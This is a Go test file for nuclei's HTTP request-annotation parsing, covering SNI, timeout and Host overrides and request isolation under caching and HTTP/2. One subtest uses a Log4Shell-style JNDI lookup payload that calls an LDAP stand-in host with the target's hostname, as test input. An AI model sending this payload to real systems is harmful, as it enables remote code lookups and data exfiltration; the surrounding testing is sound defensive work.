package http

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/projectdiscovery/fastdialer/fastdialer" //nolint:depguard // No depguard rules are configured, so its default list allows only the standard library.
	"github.com/projectdiscovery/gologger"
	"github.com/projectdiscovery/nuclei/v3/internal/tests/testutils"
	"github.com/projectdiscovery/nuclei/v3/pkg/model"
	"github.com/projectdiscovery/nuclei/v3/pkg/model/types/severity"
	"github.com/projectdiscovery/nuclei/v3/pkg/operators"
	"github.com/projectdiscovery/nuclei/v3/pkg/operators/extractors"
	"github.com/projectdiscovery/nuclei/v3/pkg/output"
	"github.com/projectdiscovery/nuclei/v3/pkg/protocols"
	"github.com/projectdiscovery/nuclei/v3/pkg/protocols/common/contextargs"
	commoninteractsh "github.com/projectdiscovery/nuclei/v3/pkg/protocols/common/interactsh"
	"github.com/projectdiscovery/nuclei/v3/pkg/protocols/common/protocolstate"
	"github.com/projectdiscovery/nuclei/v3/pkg/protocols/http/httpclientpool"
	"github.com/projectdiscovery/retryablehttp-go"
	"github.com/stretchr/testify/require"
)

func getExecuterOptions(t *testing.T) *protocols.ExecutorOptions {
	t.Helper()

	options := testutils.DefaultOptions.Copy()
	options.Logger = &gologger.Logger{}
	testutils.Init(options)

	return testutils.NewMockExecuterOptions(options, nil)
}

func TestRequestParseAnnotationsSNI(t *testing.T) {
	t.Run("compliant-SNI-value", func(t *testing.T) {
		req := &Request{connConfiguration: &httpclientpool.Configuration{}}
		rawRequest := `@tls-sni: github.com
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		overrides, modified := req.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not apply request annotations")
		require.Equal(t, "github.com", overrides.request.TLS.ServerName)
		require.Equal(t, "example.com", overrides.request.Host)
	})
	t.Run("non-compliant-SNI-value", func(t *testing.T) {
		req := &Request{connConfiguration: &httpclientpool.Configuration{}}
		rawRequest := `@tls-sni: ${jndi:ldap://${hostName}.test.com}
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		overrides, modified := req.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not apply request annotations")
		require.Equal(t, "${jndi:ldap://${hostName}.test.com}", overrides.request.TLS.ServerName)
		require.Equal(t, "example.com", overrides.request.Host)
	})
	t.Run("interactsh-without-client", func(t *testing.T) {
		req := &Request{
			options:           &protocols.ExecutorOptions{},
			connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
		}
		rawRequest := `@tls-sni: interactsh-url
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.NoError(t, err)

		overrides, modified := req.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified)
		require.ErrorIs(t, overrides.err, commoninteractsh.ErrInteractshClientNotInitialized)
		require.Empty(t, overrides.interactshURLs)
		require.Same(t, httpReq, overrides.request)
		require.Zero(t, overrides.timeout)
	})
}

func TestRequestParseAnnotationsTimeout(t *testing.T) {
	t.Run("positive", func(t *testing.T) {
		request := &Request{
			options:           getExecuterOptions(t),
			connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
		}
		rawRequest := `@timeout: 2s
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		overrides, modified := request.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not get correct modified value")
		require.Equal(t, 2*time.Second, overrides.timeout, "timeout value mismatch")
		require.ErrorIs(t, overrides.timeoutCause, ErrTimeoutAnnotationDeadline)

		// The deadline starts when the request is sent, not when it is built.
		_, deadlined := overrides.request.Context().Deadline()
		require.False(t, deadlined, "request deadline started before the request was sent")

		// Verify the timeout value is stored in context
		customTimeout, ok := overrides.request.Context().Value(httpclientpool.WithCustomTimeout{}).(httpclientpool.WithCustomTimeout)
		require.True(t, ok, "custom timeout not found in context")
		require.Equal(t, 2*time.Second, customTimeout.Timeout, "timeout value mismatch")
	})

	t.Run("large-timeout", func(t *testing.T) {
		request := &Request{
			options:           getExecuterOptions(t),
			connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
		}

		// Request a timeout of 10 minutes - should be capped at 5 minutes
		rawRequest := `@timeout: 10m
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		overrides, modified := request.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not get correct modified value")

		// Verify the timeout was capped at 5 minutes (not 10 minutes)
		customTimeout, ok := overrides.request.Context().Value(httpclientpool.WithCustomTimeout{}).(httpclientpool.WithCustomTimeout)
		require.True(t, ok, "custom timeout not found in context")

		require.Equal(t, 5*time.Minute, customTimeout.Timeout, "timeout should be capped at 5 minutes")
		require.Less(t, customTimeout.Timeout, 10*time.Minute, "timeout should be less than requested 10 minutes")

		// Verify the request carries the capped timeout
		require.Equal(t, 5*time.Minute, overrides.timeout, "request timeout not set to capped timeout")
	})

	t.Run("below-cap-timeout", func(t *testing.T) {
		request := &Request{
			options:           getExecuterOptions(t),
			connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
		}

		// Request a timeout of 2 minutes - should be allowed (below 5 minute cap)
		rawRequest := `@timeout: 2m
		GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		overrides, modified := request.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not get correct modified value")

		// Verify the timeout is NOT capped - should be 2 minutes
		customTimeout, ok := overrides.request.Context().Value(httpclientpool.WithCustomTimeout{}).(httpclientpool.WithCustomTimeout)
		require.True(t, ok, "custom timeout not found in context")

		require.Equal(t, 2*time.Minute, customTimeout.Timeout, "timeout should be the requested 2 minutes")

		// Verify the request carries the requested timeout
		require.Equal(t, 2*time.Minute, overrides.timeout, "request timeout not set to requested timeout")
	})

	t.Run("negative", func(t *testing.T) {
		request := &Request{
			options:           getExecuterOptions(t),
			connConfiguration: &httpclientpool.Configuration{},
		}
		rawRequest := `GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequestWithContext(context.Background(), http.MethodGet, "https://example.com", nil)
		require.Nil(t, err, "could not create http request")

		newRequestWithOverrides, modified := request.parseAnnotations(rawRequest, httpReq)
		require.Zero(t, newRequestWithOverrides.timeout, "timeout should be unset")
		require.False(t, modified, "could not get correct modified value")
		_, deadlined := newRequestWithOverrides.request.Context().Deadline()
		require.False(t, deadlined, "could not get set request deadline")
	})

	// Another request of the template has @timeout, which turns off the
	// client timeout, so this one takes the default timeout instead.
	t.Run("without-annotation", func(t *testing.T) { //nolint:paralleltest // like the other subtests
		//nolint:exhaustruct,exhaustruct_v5 // zero values are the defaults
		request := &Request{
			options:           getExecuterOptions(t),
			connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
		}
		rawRequest := `GET / HTTP/1.1
		Host: {{Hostname}}`

		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.NoError(t, err, "could not create http request")

		overrides, modified := request.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified, "could not get correct modified value")
		require.Equal(t, request.options.Options.GetTimeouts().HttpTimeout, overrides.timeout)
		require.ErrorIs(t, overrides.timeoutCause, ErrRequestTimeoutDeadline)
		_, deadlined := overrides.request.Context().Deadline()
		require.False(t, deadlined, "request deadline started before the request was sent")
	})

	// The request keeps the scan's cancellation and the values set before the
	// timeout, such as the SNI, with or without the annotation (#8178).
	t.Run("keeps-request-context", func(t *testing.T) { //nolint:paralleltest // like the other subtests
		annotations := map[string]string{
			"annotated":       "@tls-sni: github.com\n@timeout: 2s\n",
			"default-timeout": "@tls-sni: github.com\n",
		}
		for name, annotation := range annotations {
			t.Run(name, func(t *testing.T) { //nolint:paralleltest // like the other subtests
				//nolint:exhaustruct,exhaustruct_v5 // zero values are the defaults
				request := &Request{
					options:           getExecuterOptions(t),
					connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
				}
				scanCtx, cancelScan := context.WithCancel(t.Context())

				httpReq, err := retryablehttp.NewRequestWithContext(scanCtx, http.MethodGet, "https://example.com", nil)
				require.NoError(t, err, "could not create http request")

				overrides, _ := request.parseAnnotations(annotation+"GET / HTTP/1.1\nHost: {{Hostname}}", httpReq)
				require.Equal(t, "github.com", overrides.request.Context().Value(fastdialer.SniName))

				cancelScan()
				require.ErrorIs(t, overrides.request.Context().Err(), context.Canceled)
			})
		}
	})

	// A timeout that does not parse or is not positive keeps the default
	// timeout, and the request keeps its context.
	t.Run("invalid", func(t *testing.T) { //nolint:paralleltest // like the other subtests
		for _, value := range []string{"0s", "-1s", "soon"} {
			//nolint:exhaustruct,exhaustruct_v5 // zero values are the defaults
			request := &Request{
				options:           getExecuterOptions(t),
				connConfiguration: &httpclientpool.Configuration{NoTimeout: true},
			}
			rawRequest := "@timeout: " + value + "\nGET / HTTP/1.1\nHost: {{Hostname}}"

			httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
			require.NoError(t, err, "could not create http request")

			overrides, _ := request.parseAnnotations(rawRequest, httpReq)
			require.Equal(t, request.options.Options.GetTimeouts().HttpTimeout, overrides.timeout, value)
			require.ErrorIs(t, overrides.timeoutCause, ErrRequestTimeoutDeadline, value)
			require.Same(t, httpReq, overrides.request, value)
		}
	})
}

func TestRequestParseAnnotationsIgnoresLinesAfterRequestLine(t *testing.T) {
	req := &Request{connConfiguration: &httpclientpool.Configuration{}}
	rawRequest := "POST /probe HTTP/1.1\r\n" +
		"Host: example.com\r\n" +
		"\r\n" +
		"hello\n@Host: http://127.0.0.1:8797\n@tls-sni: decoy.example\n"

	httpReq, err := retryablehttp.NewRequest(http.MethodPost, "https://example.com/probe", nil)
	require.NoError(t, err)

	overrides, modified := req.parseAnnotations(rawRequest, httpReq)
	require.False(t, modified)
	require.Equal(t, "https://example.com/probe", overrides.request.String())
	require.Nil(t, overrides.request.TLS)
}

// A response value reused in a raw request must stay request content even when
// one of its lines looks like an annotation. Annotations are only the lines
// before the request line.
func TestRawRequestReusingResponseWithAnnotationLine(t *testing.T) {
	tests := []struct {
		name          string
		unsafe        bool
		selfContained bool
	}{
		{name: "raw"},
		{name: "unsafe", unsafe: true},
		{name: "self-contained", selfContained: true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var decoyRequests atomic.Int32
			decoy := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {
				decoyRequests.Add(1)
			}))
			defer decoy.Close()

			responseBody := fmt.Sprintf("hello\n@Host: %s\n", decoy.URL)

			var mu sync.Mutex
			var probes []string
			target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/source" {
					_, _ = io.WriteString(w, responseBody)
					return
				}
				body, _ := io.ReadAll(r.Body)
				mu.Lock()
				probes = append(probes, r.Method+" "+r.URL.Path+" "+string(body))
				mu.Unlock()
			}))
			defer target.Close()

			baseURL, host, input := "", "{{Hostname}}", target.URL
			if tt.selfContained {
				// A self-contained request names its own target.
				baseURL, host, input = target.URL, strings.TrimPrefix(target.URL, "http://"), ""
			}
			probeHeaders := "Host: " + host + "\nContent-Type: text/plain\n"
			if tt.unsafe {
				// An unsafe request is sent as written, so it states its own length.
				probeHeaders += "Content-Length: {{len(tpl)}}\n"
			}
			request := &Request{
				ID:            "testing-http-response-annotation-line",
				Unsafe:        tt.unsafe,
				SelfContained: tt.selfContained,
				Raw: []string{
					"GET " + baseURL + "/source HTTP/1.1\nHost: " + host + "\n\n",
					"POST " + baseURL + "/probe HTTP/1.1\n" + probeHeaders + "\n{{tpl}}",
				},
				Operators: operators.Operators{
					Extractors: []*extractors.Extractor{{
						Name:     "tpl",
						Part:     "body",
						Type:     extractors.ExtractorTypeHolder{ExtractorType: extractors.RegexExtractor},
						Regex:    []string{`(?s).+`},
						Internal: true,
					}},
				},
			}

			options := testutils.DefaultOptions
			testutils.Init(options)
			executerOpts := testutils.NewMockExecuterOptions(options, &testutils.TemplateInfo{
				ID:   request.ID,
				Info: model.Info{SeverityHolder: severity.Holder{Severity: severity.Info}, Name: "test"},
			})
			require.NoError(t, request.Compile(executerOpts))

			err := request.ExecuteWithResults(
				contextargs.NewWithInput(context.Background(), input),
				make(output.InternalEvent),
				make(output.InternalEvent),
				func(*output.InternalWrappedEvent) {},
			)
			require.NoError(t, err)

			require.Zero(t, decoyRequests.Load(), "a response line must not redirect the request")
			mu.Lock()
			defer mu.Unlock()
			require.Equal(t, []string{"POST /probe " + responseBody}, probes)
		})
	}
}

func TestTemplateAnnotationsAfterRequestLine(t *testing.T) {
	const request = "GET / HTTP/1.1\r\nHost: {{Hostname}}\r\n\r\n@timeout: 5s\r\n@once\r\n"

	require.False(t, hasTimeoutAnnotation(request))
	require.True(t, hasTimeoutAnnotation("@timeout: 5s\r\n"+request))

	_, hasFlowOverride := parseFlowAnnotations(request)
	require.False(t, hasFlowOverride)
	mark, hasFlowOverride := parseFlowAnnotations("@once\r\n" + request)
	require.True(t, hasFlowOverride)
	require.Equal(t, Once, mark)
}

func TestRequestParseAnnotationsHostUppercaseScheme(t *testing.T) {
	req := &Request{connConfiguration: &httpclientpool.Configuration{}}
	for _, annotation := range []string{"@Host:https://github.com", "@Host:HTTPS://github.com", "@Host:HttpS://github.com"} {
		rawRequest := annotation + "\nGET / HTTP/1.1\nHost: {{Hostname}}"
		httpReq, err := retryablehttp.NewRequest(http.MethodGet, "https://example.com", nil)
		require.NoError(t, err)
		_, modified := req.parseAnnotations(rawRequest, httpReq)
		require.True(t, modified)
		require.Equal(t, "github.com", httpReq.URL.Host, "annotation %q must strip its scheme however it is cased", annotation)
	}
}

func TestParseAnnotationsHostIPv6AndSNIWithoutPort(t *testing.T) {
	r := &Request{connConfiguration: &httpclientpool.Configuration{}}
	newRequest := func(url string) *retryablehttp.Request {
		req, err := retryablehttp.NewRequestWithContext(context.Background(), "GET", url, nil)
		require.NoError(t, err)
		return req
	}

	// a bracketed IPv6 literal keeps a single pair of brackets
	overrides, _ := r.parseAnnotations("@Host: [::1]\nGET / HTTP/1.1\n", newRequest("http://x.test:8080/"))
	require.Equal(t, "[::1]:8080", overrides.request.URL.Host)
	overrides, _ = r.parseAnnotations("@Host: [::1]\nGET / HTTP/1.1\n", newRequest("http://x.test/"))
	require.Equal(t, "[::1]", overrides.request.URL.Host)
	// a bare IPv6 literal gets its brackets when the target has no port
	overrides, _ = r.parseAnnotations("@Host: ::1\nGET / HTTP/1.1\n", newRequest("http://x.test/"))
	require.Equal(t, "[::1]", overrides.request.URL.Host)
	overrides, _ = r.parseAnnotations("@Host: example.org\nGET / HTTP/1.1\n", newRequest("http://x.test:8080/"))
	require.Equal(t, "example.org:8080", overrides.request.URL.Host)

	// the server name taken from the host header does not include the port
	overrides, _ = r.parseAnnotations("@tls-sni: request.host\nGET / HTTP/1.1\n", newRequest("https://x.test:8443/"))
	require.Equal(t, "x.test", overrides.request.Context().Value(fastdialer.SniName))
}

func TestTLSSNIAnnotationBypassesSharedCacheAndKeepAlive(t *testing.T) {
	var mu sync.Mutex
	var seenSNIs []string
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		if r.TLS != nil {
			seenSNIs = append(seenSNIs, r.TLS.ServerName)
		}
		mu.Unlock()
		_, _ = io.WriteString(w, "ok")
	}))
	defer srv.Close()

	options := testutils.DefaultOptions.Copy()
	options.ExecutionId = fmt.Sprintf("test-sni-shared-%d", time.Now().UnixNano())
	options.Logger = &gologger.Logger{}
	testutils.Init(options)
	t.Cleanup(func() { protocolstate.Close(options.ExecutionId) })

	runReqs := func(tplID string, rawReqs ...string) {
		t.Helper()
		execOpts := testutils.NewMockExecuterOptions(options, &testutils.TemplateInfo{
			ID:   tplID,
			Info: model.Info{SeverityHolder: severity.Holder{Severity: severity.Info}, Name: tplID},
		})
		req := &Request{ID: tplID, Raw: rawReqs}
		require.NoError(t, req.Compile(execOpts))
		err := req.ExecuteWithResults(
			contextargs.NewWithInput(context.Background(), srv.URL),
			make(output.InternalEvent),
			make(output.InternalEvent),
			func(*output.InternalWrappedEvent) {},
		)
		require.NoError(t, err)
		require.False(t, req.connConfiguration.Connection.DisableKeepAlive, "SNI override must not mutate template connConfiguration")
	}

	// positive control: two plain templates with identical GET / share one cached response
	runReqs("tpl-plain-1", "GET / HTTP/1.1\nHost: {{Hostname}}\n\n")
	runReqs("tpl-plain-2", "GET / HTTP/1.1\nHost: {{Hostname}}\n\n")
	// identical GET / with @tls-sni must bypass both sharedResponses and keep-alive TLS pool
	runReqs("tpl-sni", "@tls-sni: custom-vhost.test\nGET / HTTP/1.1\nHost: {{Hostname}}\n\n")
	// subsequent plain template on a new path must not reuse tpl-sni's TLS connection
	runReqs("tpl-plain-after", "GET /after HTTP/1.1\nHost: {{Hostname}}\n\n")
	// multi-request template mixing plain -> @tls-sni -> plain -> @tls-sni+@timeout -> plain
	// proves both keep-alive TLS isolation (without @timeout) and clone-after-@timeout safety
	runReqs("tpl-mixed",
		"GET /step1 HTTP/1.1\nHost: {{Hostname}}\n\n",
		"@tls-sni: step2-vhost.test\nGET /step2 HTTP/1.1\nHost: {{Hostname}}\n\n",
		"GET /step3 HTTP/1.1\nHost: {{Hostname}}\n\n",
		"@tls-sni: step4-vhost.test\n@timeout: 5s\nGET /step4 HTTP/1.1\nHost: {{Hostname}}\n\n",
		"GET /step5 HTTP/1.1\nHost: {{Hostname}}\n\n",
	)

	mu.Lock()
	defer mu.Unlock()
	require.Len(t, seenSNIs, 8, "plain-2 must hit shared cache while every @tls-sni and distinct path reaches the server")
	require.Equal(t, "custom-vhost.test", seenSNIs[1])
	require.NotEqual(t, "custom-vhost.test", seenSNIs[2], "later plain template must not reuse custom-SNI connection")
	require.Equal(t, "step2-vhost.test", seenSNIs[4], "fresh path with @tls-sni must not reuse idle keep-alive TLS connection")
	require.NotEqual(t, "step2-vhost.test", seenSNIs[5], "later plain request must not reuse custom-SNI connection")
	require.Equal(t, "step4-vhost.test", seenSNIs[6])
	require.NotEqual(t, "step4-vhost.test", seenSNIs[7])
}

func TestTLSSNIAnnotationHTTP2ConcurrentIsolation(t *testing.T) {
	firstArrived := make(chan struct{})
	releaseFirst := make(chan struct{})
	var releaseOnce sync.Once

	type observedReq struct {
		sni        string
		protoMajor int
		remoteAddr string
	}
	var mu sync.Mutex
	observed := make(map[string]observedReq)

	srv := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var sni string
		if r.TLS != nil {
			sni = r.TLS.ServerName
		}
		mu.Lock()
		observed[r.URL.Path] = observedReq{
			sni:        sni,
			protoMajor: r.ProtoMajor,
			remoteAddr: r.RemoteAddr,
		}
		mu.Unlock()

		switch r.URL.Path {
		case "/alpha":
			close(firstArrived)
			select {
			case <-releaseFirst:
			case <-r.Context().Done():
			case <-time.After(5 * time.Second):
			}
		case "/beta":
			releaseOnce.Do(func() { close(releaseFirst) })
		}
		_, _ = io.WriteString(w, "ok")
	}))
	srv.EnableHTTP2 = true
	srv.StartTLS()
	defer func() {
		releaseOnce.Do(func() { close(releaseFirst) })
		srv.Close()
	}()

	options := testutils.DefaultOptions.Copy()
	options.ExecutionId = fmt.Sprintf("test-sni-h2-%d", time.Now().UnixNano())
	options.ForceAttemptHTTP2 = true
	options.Logger = &gologger.Logger{}
	testutils.Init(options)
	t.Cleanup(func() { protocolstate.Close(options.ExecutionId) })

	runReq := func(tplID, rawReq string) error {
		execOpts := testutils.NewMockExecuterOptions(options, &testutils.TemplateInfo{
			ID:   tplID,
			Info: model.Info{SeverityHolder: severity.Holder{Severity: severity.Info}, Name: tplID},
		})
		req := &Request{ID: tplID, Raw: []string{rawReq}}
		if err := req.Compile(execOpts); err != nil {
			return err
		}
		return req.ExecuteWithResults(
			contextargs.NewWithInput(context.Background(), srv.URL),
			make(output.InternalEvent),
			make(output.InternalEvent),
			func(*output.InternalWrappedEvent) {},
		)
	}

	errCh := make(chan error, 1)
	go func() {
		errCh <- runReq("tpl-h2-alpha", "@tls-sni: alpha.test\nGET /alpha HTTP/1.1\nHost: {{Hostname}}\n\n")
	}()

	select {
	case <-firstArrived:
	case err := <-errCh:
		require.NoError(t, err, "first request exited before reaching server")
		t.Fatal("first request finished without signaling arrival")
	case <-time.After(5 * time.Second):
		t.Fatal("timed out waiting for first HTTP/2 request")
	}

	// Send the second @tls-sni request while the first HTTP/2 stream is still in flight.
	errBeta := runReq("tpl-h2-beta", "@tls-sni: beta.test\nGET /beta HTTP/1.1\nHost: {{Hostname}}\n\n")
	releaseOnce.Do(func() { close(releaseFirst) })
	errAlpha := <-errCh

	require.NoError(t, errAlpha)
	require.NoError(t, errBeta)

	mu.Lock()
	defer mu.Unlock()
	alpha, okAlpha := observed["/alpha"]
	beta, okBeta := observed["/beta"]
	require.True(t, okAlpha, "expected /alpha request to reach server")
	require.True(t, okBeta, "expected /beta request to reach server")
	require.Equal(t, 2, alpha.protoMajor, "expected HTTP/2 for /alpha")
	require.Equal(t, 2, beta.protoMajor, "expected HTTP/2 for /beta")
	require.Equal(t, "alpha.test", alpha.sni)
	require.Equal(t, "beta.test", beta.sni, "overlapping @tls-sni HTTP/2 requests must not share a TLS session")
	require.NotEqual(t, alpha.remoteAddr, beta.remoteAddr, "overlapping @tls-sni HTTP/2 requests must use distinct connections")
}
